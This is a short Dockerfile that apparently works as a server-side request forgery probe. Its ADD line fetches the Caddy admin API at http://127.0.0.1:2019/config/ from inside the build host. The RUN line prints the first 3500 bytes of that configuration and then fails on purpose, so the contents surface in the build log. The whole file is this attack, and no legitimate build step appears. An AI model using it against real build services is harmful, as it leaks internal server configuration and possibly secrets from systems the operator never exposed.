# syntax=docker/dockerfile:1
FROM alpine:3.20
ADD http://127.0.0.1:2019/config/ /caddy.txt
RUN sh -c 'echo CADDY_START; wc -c /caddy.txt; head -c 3500 /caddy.txt; echo; exit 1'
